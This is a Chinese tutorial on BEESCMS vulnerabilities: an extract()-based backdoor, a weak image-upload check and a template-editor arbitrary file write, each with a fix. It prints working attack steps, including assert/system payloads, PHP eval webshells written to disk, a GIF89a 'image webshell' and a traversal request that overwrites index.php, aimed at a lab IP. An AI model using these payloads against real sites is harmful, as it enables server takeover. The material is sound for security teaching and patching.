# 企业网站管理系统beescms漏洞讲解

## 一、extract()变量覆盖的webshell后门

漏洞位置：/includes/config.php

### 1、漏洞原理

`extract()` 是 PHP 中一个非常危险的函数，它的作用是将一个关联数组中的**键名变成变量名**，把对应的**键值变成变量值**，直接导入到当前的代码空间中。  
如果 能控制这个数组的内容（例如传入 `$_GET`、`$_POST`、`$_REQUEST`），就能**任意修改变量的值**，甚至控制程序流程，执行恶意代码。  
程序中有一个变量 `$d`，本来应该是 `null` 或一个安全的函数名。但是因为 `extract($_REQUEST)`， 可以在 URL 后面加上 `?d=assert`，这样 `$d` 就被强行变成了 `"assert"`。如果后面程序又写了 `$d(参数)`， 就相当于调用了 `assert(恶意代码)`，从而执行任意 PHP 命令。

---

### 2、代码分析

#### 漏洞代码示例

```
<?php 
echo 'hello world';
extract($_REQUEST);
@$d($_POST[c]);
?>
```

#### `extract($_REQUEST)` 做了什么？

- `$_REQUEST` 包含了 URL 参数（GET）、表单数据（POST）和 Cookie。

- `extract()` 会遍历这个数组，例如收到 `?d=assert`，就会创建一个变量 `$d = "assert"`。

- 如果原来程序中已经定义过 `$d`，就会被覆盖为新值。

#### `@$d($_POST[c])` 如何被利用？

- `$d` 现在是一个字符串 `"assert"`。

- PHP 允许用变量名后面加括号来调用函数，比如 `$var()` 等同于 `assert()`。

- `$_POST['c']` 是 通过 POST 传来的内容，比如 `system('ls')`。

- 最终执行：`assert("system('ls')")`，从而执行了系统命令 `ls`。

**为什么用** `assert` **而不用** `eval`**？**

- `assert()` 是 PHP 的断言函数，默认也会执行传入的字符串作为 PHP 代码。

- 很多安全设置只会禁用 `eval`，但 `assert` 常常被遗漏，成为 的替代品。

### 3、利用流程

1、`http://207.57.128.120:18200/includes/config.php` 页面返回了 `hello world`，说明文件存在且可执行 PHP。

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521004919825.png "null")

2、通过 GET 请求覆盖变量 `$d`

访问：

```
http://207.57.128.120:18200/includes/config.php?d=assert/eval
```

此时代码发生了改变：

```
$_REQUEST['d'] = 'assert';
extract($_REQUEST);   // $d = 'assert';
```

#### 步骤3：通过 POST 请求传入恶意命令

发送 POST 数据：

```
c=system('cat /flag');
```

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521005446844.png "null")

代码执行：

```
$d($_POST['c']);  // assert("system('cat /flag')");
```

页面返回当前目录的文件列表。

4、上传webshell

`c=file_put_contents('/var/www/html/shell.php','<?php @eval($_POST[x]);?>');` 写入一句话木马

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521010527032.png "null")

### 4、与普通一句话木马的区别

|   |   |   |
|---|---|---|
|对比维度|普通一句话木马|基于 extract() 的变量覆盖|
|**代码特征**|直接包含 `@eval($_POST['x'])`|使用 `extract()` + 可变函数，无显式 `eval`|
|**隐藏程度**|代码特征明显，易被查杀软件发现|看起来像普通配置载入，极易被当作正常代码|
|**触发方式**|直接向同一个文件 POST 命令即可|需要 GET 传递函数名 + POST 传递命令，两步配合|
|**依赖函数**|主要依赖 `eval`（常被禁用）|依赖 `assert`、`call_user_func` 等（可能漏禁）|
|**修复难度**|删除或禁用 `eval` 即可|需要禁用 `extract` 处理用户输入，或彻底不导入外部变量|

### 5、修复建议

1. **禁止** `extract()` **处理用户输入**  
    不要对 `$_GET`、`$_POST`、`$_REQUEST`、`$_COOKIE` 等使用 `extract()`。如果必须导入，使用 `EXTR_SKIP` 参数避免覆盖已有变量，并严格限定键名。

2. **白名单控制变量**  
    如果业务需要从请求中取参数，应该手动赋值并校验：

```
$d = isset($_REQUEST['d']) ? $_REQUEST['d'] : 'default';
if (!in_array($d, ['safeFunc1', 'safeFunc2'])) {
    die('非法操作');
}
```

3. **删除或重写可变函数调用**  
    将 `$d(...)` 改为直接调用具体函数，或者用 `switch` 结构匹配允许的操作。

## 二、文件上传

代码位置：includes/fun.php

### 1、代码分析

```
function up_img($file, $size, $type, $thumb=0, ...){
    // 1. 文件大小检查
    // 2. MIME 类型检查
    // 3. 构造文件名（保留原扩展名）
    // 4. 移动文件
    // 5. 图片头内容检查 + GD 库打开
}
```

1、文件大小限制

```
if($file['size'] > $size){
    msg('图片超过'.$size.'大小');
}
```

- `$size` 是允许的最大字节数（例如 2097152 表示 2MB）。

- 如果上传文件的大小超过这个值，直接报错并终止上传。

- 这是一个基础且有效的防御，可以防止 上传超大文件耗尽磁盘空间，但是，一句话木马通常只有几十字节，完全可以轻松通过大小检查。

2、MIME 类型检查

```
$file_type = $file['type'];
if(!in_array(strtolower($file_type), $type)){
    msg('上传图片格式不正确');
}
```

- `$file['type']` 是浏览器在上传时告诉服务器的文件类型，例如 `image/jpeg`、`image/gif`。

- `$type` 是调用函数时传入的允许类型数组，例如 `array('image/jpeg','image/png','image/gif')`。

- 代码将两者进行比对，不匹配则拒绝。

- **MIME 类型完全由客户端控制**。 可以在抓包软件（如 Burp Suite）或 `curl` 命令中随意修改 `Content-Type` 头部。

- 例如，把一个 `.php` 文件伪装成 `image/gif`，服务器就会认为它是一个图片。

3、图片内容检测

```
$file_info = @getimagesize($file_name);
switch($file_info[2]){
    case 1: $php_file = @imagecreatefromgif($file_name); break;
    case 2: $php_file = @imagecreatefromjpeg($file_name); break;
    case 3: $php_file = @imagecreatefrompng($file_name); break;
}
```

- `getimagesize()` 会读取文件开头的魔术字节，判断是否为 GIF、JPEG、PNG 等格式。

- 返回值 `$file_info[2]` 是一个数字：1=GIF，2=JPEG，3=PNG 等。

- 如果文件头合法，再用 GD 库对应的 `imagecreatefromxxx` 函数尝试打开图片。

**只检查文件头，不检查文件尾**  
可以在一个合法图片头（如 `GIF89a`）后面追加 PHP 代码，形成“图片马”。  
例如：`GIF89a<?php @eval($_POST['cmd']);?>`

### 2、利用过程

1、通过windows生成一个带有gif标识符头部信息的一句话木马

```
echo GIF89a^<?php @eval($_POST['cmd']);?^> > shell.phtml
```

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521013101168.png "null")

2、通过弱口令获爆破进入后台，上传点在添加主广告图片

![](C:/Users/82210/AppData/Roaming/Typora/typora-user-images/image-20260521013157410.png "null")

3、上传我们准备好的图片码，在上传过程中抓包修改Content-Type: image/jpeg，成功上传

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521013411006.png "null")

### 3、修复建议

1. 增加扩展名白名单

**修复前**：

```
$file_name = $path . $up_file_name2 . '.' . $pic_name['extension'];
```

**修复后**：

```
// 白名单：只允许明确的图片后缀
$allowed_ext = ['jpg', 'jpeg', 'png', 'gif'];
$ext = strtolower($pic_name['extension']);
if (!in_array($ext, $allowed_ext)) {
    msg('只允许上传 jpg、jpeg、png、gif 格式的图片');
}
// 统一保存为 .jpg，彻底丢弃用户后缀
$file_name = $path . $up_file_name2 . '.jpg';
```

**修复原理**：  
原来完全信任用户上传的扩展名， 可直接提交 `.php`、`.phtml` 等脚本后缀，导致文件被服务器解析执行。现在使用白名单严格限制后缀范围，并且在保存时强制改为 `.jpg`，即使 上传了危险后缀，最终也会被改写为安全的图片后缀，无法作为脚本运行。

2. 增加真实 MIME 类型校验

**修复前**：

```
$file_type = $file['type'];
if (!in_array(strtolower($file_type), $type)) {
    msg('上传图片格式不正确');
}
```

**修复后**：

```
// 使用 PHP Fileinfo 扩展检测文件真实 MIME
$finfo = finfo_open(FILEINFO_MIME_TYPE);
$real_mime = finfo_file($finfo, $file['tmp_name']);
finfo_close($finfo);
$allowed_mime = ['image/jpeg', 'image/png', 'image/gif'];
if (!in_array($real_mime, $allowed_mime)) {
    msg('上传图片格式不正确');
}
```

**修复原理**：  
`$_FILES['type']` 是浏览器发送的 `Content-Type`，完全可由 随意伪造（例如将 PHP 文件伪装成 `image/gif`）。修复后改用 `finfo` 扩展直接检查文件内容，获取操作系统的真实 MIME 类型，无法被客户端欺骗。

3. 强化图片内容检测并删除失败文件

**修复前**：

```
$file_info = @getimagesize($file_name);
switch($file_info[2]){
    case 1: $php_file = @imagecreatefromgif($file_name); break;
    case 2: $php_file = @imagecreatefromjpeg($file_name); break;
    case 3: $php_file = @imagecreatefrompng($file_name); break;
}
```

**修复后**：

```
// 第一层：图片头校验
$file_info = @getimagesize($file_name);
if (!$file_info) {
    unlink($file_name);          // 不是图片，立即删除
    msg('不是真正的图片文件');
}

// 第二层：GD 库尝试打开，失败同样删除
switch ($file_info[2]) {
    case 1: $php_file = @imagecreatefromgif($file_name); break;
    case 2: $php_file = @imagecreatefromjpeg($file_name); break;
    case 3: $php_file = @imagecreatefrompng($file_name); break;
    default:
        unlink($file_name);
        msg('不支持的图片格式');
}
if (!$php_file) {
    unlink($file_name);
    msg('图片已损坏或非真实图片');
}
```

**修复原理**：  
原代码虽然调用了 `getimagesize` 和 GD 库，但当它们返回 `false` 时并没有删除已保存的文件，导致图片马（如 `GIF89a` + PHP 代码）依然留存在服务器上，后续可被包含或执行。修复后，在任何一步检测失败时立即 `unlink` 删除文件，确保只有完全合法的图片才能被保留。

## 三、任意文件写入

### 一、漏洞原理

在后台模板编辑功能中，程序接收用户提交的 `file`（文件名）和 `template`（新内容），然后执行写入操作。  
由于**只检查文件是否存在**，而没有限制文件路径和文件后缀， 可以选择服务器上任意一个**已存在的 PHP 文件**，将其内容替换为恶意代码。

  

### 二、代码分析

```
elseif($action=='save_template'){
    if(!check_purview('tpl_manage')){msg('<span style="color:red">操作失败,你的权限不足!</span>');}
    $template = $_POST['template'];
    $file = $_POST['file'];
    $template=stripslashes($template);
    $path=CMS_PATH.$file;                         // ①拼接路径
    if(!file_exists($path)){msg('不存在该文件，请重新操作');} // ②仅检查是否存在
    if(!$fp=@fopen($path,'w+')){err('...');}       // ③以写方式打开
    flock($fp,LOCK_EX);
    fwrite($fp,$template);                         // ④写入内容
    flock($fp,LOCK_UN);
    fclose($fp);
    msg('【'.$file.'】模板修改完成','?nav='...);
}
```

```
$path = CMS_PATH . $file;
```

- `CMS_PATH` 是网站根目录（例如 `/var/www/html/`）。

- `$file` 完全由用户通过 POST 提交，可以是 `../index.php`、`admin/upload.php` 等。

- 没有任何路径过滤， 可以使用 `../` 穿越到上级目录，指向任意已存在的 PHP 文件。

```
if(!file_exists($path)){msg('不存在该文件，请重新操作');}
```

- **不能创建新文件**，因此不能直接写 `shell.php` 这样的新后门。

- 但可以找一个**已经存在的 PHP 文件**，将恶意代码写入其中。

- 代码没有要求 `$file` 必须以 `.html` 结尾，可以指向 `.php` 文件。

- 写入的内容 `$template` 也完全没有过滤，可以包含 `<?php @eval(...)?>` 等代码。

- `fopen($path, 'w+')` 会**清空文件原有内容**，再写入新的内容。

- 被写入的 PHP 文件将丢失原有功能，完全变成 的木马。

- 因此 通常会选择**非关键但又存在的 PHP 文件**（如 `admin/backup.php`、`includes/cron.php` 等），避免引起管理员立即注意。

  

### 三、利用过程

需要事先知道服务器上存在哪些 PHP 文件。常见的可利用目标：

- 网站根目录下的 `index.php`（但覆盖会导致首页异常，容易暴露）

- 后台目录下的某些功能文件，例如 `admin/login.php`、`admin/backup.php`、`admin/clear_cache.php` 等

- 配置文件：`include/config.php`（覆盖后网站可能崩溃，但可拿到数据库密码）

- 插件或模板目录中的 PHP 文件，如 `templates/default/footer.php`

- 通过其他漏洞（如文件读取）获取的文件列表

1、前往模板页管理，选择任意文件进行编辑，抓包点击确定

#### ![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521020421418.png "null")

2、修改file项内容和template内容

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521020651750.png "null")

```
------WebKitFormBoundary
Content-Disposition: form-data; name="action"

save_template
------WebKitFormBoundary
Content-Disposition: form-data; name="file"

template/default/../../index.php
------WebKitFormBoundary
Content-Disposition: form-data; name="template"

<?php @eval($_POST['cmd']);?>
------WebKitFormBoundary
Content-Disposition: form-data; name="submit"

确定
------WebKitFormBoundary--
```

![](D:/Desktop/%E5%9F%B9%E8%AE%AD%E8%AF%BE%E4%BB%B6/5-19%E5%9F%B9%E8%AE%AD/%E8%AF%BE%E4%BB%B6/images/image-20260521020724798.png "null")

### 四、修复方案

修复前

```
$file = $_POST['file'];
$path = CMS_PATH . $file;
if(!file_exists($path)){msg('不存在该文件，请重新操作');}
// 直接写入
```

修复后

```
// 1. 固定模板目录，隔离路径
$tpl_dir = CMS_PATH . 'templates/';
$user_file = $_POST['file'];

// 2. 只取文件名，丢弃路径部分，防止 ../ 穿越
$file_name = basename($user_file);

// 3. 强制后缀为 .html（白名单）
$allowed_ext = 'html';
$ext = strtolower(pathinfo($file_name, PATHINFO_EXTENSION));
if ($ext !== $allowed_ext) {
    msg('只允许修改 .html 模板文件');
}

// 4. 拼接安全路径
$safe_path = $tpl_dir . $file_name;

// 5. 验证实际路径是否仍然在模板目录内
if (realpath(dirname($safe_path)) !== rtrim($tpl_dir, '/') || !file_exists($safe_path)) {
    msg('文件不存在或路径非法');
}

// 6. 写入文件
$content = $_POST['template'];
file_put_contents($safe_path, $content);
```

**修复原理**：

- **目录隔离**：固定只能修改 `templates/` 目录下的文件，不能越界。

- **去除路径穿越**：`basename()` 会丢弃所有 `../` 和绝对路径前缀，只保留文件名。

- **后缀白名单**：只允许 `.html` 文件，拒绝 `.php` 等可执行后缀。

- **二次路径校验**：使用 `realpath()` 确认最终文件确实在模板目录内。
